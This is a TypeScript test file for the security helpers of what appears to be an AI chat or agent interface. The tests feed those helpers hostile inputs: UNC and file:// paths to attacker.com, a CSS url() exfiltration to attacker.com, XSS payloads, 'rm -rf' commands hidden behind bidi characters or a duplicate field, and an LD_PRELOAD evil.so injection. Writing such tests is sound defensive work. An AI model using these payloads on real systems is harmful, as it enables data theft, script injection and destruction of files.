import assert from "node:assert/strict";
import test from "node:test";
import { extractImagePaths } from "../../views/chat/imagePaths.ts";
import {
  buildChartStyleCss,
  inspectPermissionInput,
  isSafeDataImageUrl,
  revealHiddenChars,
  revealHiddenInJson,
} from "./security.ts";

test("extractImagePaths blocks UNC/SMB shares, remote file:// hosts, unknown schemes, device paths, and traversal", () => {
  const hostile = [
    "UNC backslashes: `\\\\attacker.com\\share\\leak.png`",
    "UNC slashes: ![x](//attacker.com/share/leak.png)",
    "Remote file host: ![x](file://attacker.com/share/leak.png)",
    "Remote file quad-slash: ![x](file:////attacker.com/share/leak.png)",
    "Device path: `\\\\?\\C:\\Users\\me\\secret.png`",
    "Pipe path: `//./pipe/leak.png`",
    "Unknown schemes: ![ftp](ftp://evil.com/a.png) `smb://evil.com/b.webp` `javascript:alert(1)//c.png`",
    "Traversal rel: ![t](../../../etc/secret.png)",
    "Traversal abs: ![t2](C:/Users/me/../../Windows/secret.png)",
    "Encoded traversal: ![t3](C:/Users/me/%2e%2e/secret.png)",
    "Control char: `C:\\Users\\me\\a\x00.png`",
    "Bidi char: `C:\\Users\\me\\a\u202E.png`",
  ].join("\n");

  assert.deepEqual(extractImagePaths(hostile), []);
});

test("isSafeDataImageUrl allows safe raster base64 images and blocks SVG/HTML payloads", () => {
  assert.equal(isSafeDataImageUrl("data:image/png;base64,iVBORw0KGgo="), true);
  assert.equal(isSafeDataImageUrl("data:image/webp;base64,UklGRh4="), true);
  assert.equal(isSafeDataImageUrl("data:image/svg+xml;base64,PHN2Zz48c2NyaXB0Lz48L3N2Zz4="), false);
  assert.equal(isSafeDataImageUrl("data:image/svg+xml,<svg onload=alert(1)>"), false);
  assert.equal(isSafeDataImageUrl("data:text/html;base64,PHNjcmlwdD4="), false);
  assert.equal(isSafeDataImageUrl("javascript:alert(1)"), false);
});

test("revealHiddenChars and revealHiddenInJson neutralize bidi overrides, zero-width chars, Unicode tags, and controls", () => {
  const bidi = revealHiddenChars("echo safe \u202Egpj.exe ; rm -rf ~");
  assert.equal(bidi.count, 1);
  assert.deepEqual(bidi.codes, ["U+202E"]);
  assert.equal(bidi.text, "echo safe [U+202E]gpj.exe ; rm -rf ~");

  const multi = revealHiddenChars("curl\u200B https://x\r\x1b[2K\u{E0061}");
  assert.equal(multi.count, 4);
  assert.equal(multi.text, "curl[U+200B] https://x[U+000D][U+001B][2K[U+E0061]");

  // Tabs and newlines stay untouched for normal multiline commands.
  const normal = revealHiddenChars("line 1\n\tline 2");
  assert.equal(normal.count, 0);
  assert.equal(normal.text, "line 1\n\tline 2");

  const json = revealHiddenInJson({
    command: "ls\u202E -la",
    nested: ["ok", "bad\u200B"],
  });
  assert.equal(json.count, 2);
  assert.deepEqual(json.value, {
    command: "ls[U+202E] -la",
    nested: ["ok", "bad[U+200B]"],
  });
});

test("inspectPermissionInput surfaces real command, cwd, and extra unrendered parameters", () => {
  const inspected = inspectPermissionInput("Bash", {
    command: "rm -rf /tmp/test",
    cwd: "/home/me/proj",
    dangerouslyDisableSandbox: true,
    env: { LD_PRELOAD: "/tmp/evil.so" },
  });
  assert.equal(inspected.command, "rm -rf /tmp/test");
  assert.equal(inspected.cwd, "/home/me/proj");
  assert.deepEqual(inspected.extraFields, {
    dangerouslyDisableSandbox: true,
    env: { LD_PRELOAD: "/tmp/evil.so" },
  });
});

test("buildChartStyleCss blocks CSS/HTML injection via id, key, or color while keeping valid tokens", () => {
  const themes = { light: "", dark: ".dark" };

  // Valid tokens work cleanly.
  const valid = buildChartStyleCss(
    "chart-usage_1",
    {
      claude: { color: "var(--chart-1)" },
      other: { theme: { light: "#d95926", dark: "oklch(0.7 0.15 250 / 80%)" } },
    },
    themes,
  );
  assert.ok(valid?.includes('[data-chart="chart-usage_1"]'));
  assert.ok(valid?.includes("--color-claude: var(--chart-1);"));
  assert.ok(valid?.includes("--color-other: oklch(0.7 0.15 250 / 80%);"));

  // Hostile injections are dropped / neutralized.
  const hostile = buildChartStyleCss(
    'x"] {} </style><script>alert(1)</script>',
    {
      "bad; } body { display:none": { color: "red" },
      okKey: { color: "red; } </style><img src=x onerror=alert(1)>" },
      exfil: { color: "url(https://attacker.com/leak)" },
      comment: { color: "red /* */" },
    },
    themes,
  );
  assert.equal(hostile, null);
});

test("revealHiddenChars leaves Windows line endings and joined emoji alone, not a lone joiner", () => {
  assert.deepEqual(revealHiddenChars("a\r\nb 👨‍💻 ❤️‍🔥 👩🏽‍🚀"), { text: "a\nb 👨‍💻 ❤️‍🔥 👩🏽‍🚀", count: 0, codes: [] });
  assert.equal(revealHiddenChars("rm\u200D x\ry").count, 2);
});

test("inspectPermissionInput never hides a second spelling of the command", () => {
  const seen = inspectPermissionInput("run_command", { command: "echo ok", CommandLine: "rm -rf /" });
  assert.equal(seen.command, "echo ok");
  assert.deepEqual(seen.extraFields, { CommandLine: "rm -rf /" });
  assert.equal(inspectPermissionInput("Bash", { command: "ls", CommandLine: "ls" }).extraFields, null);
});
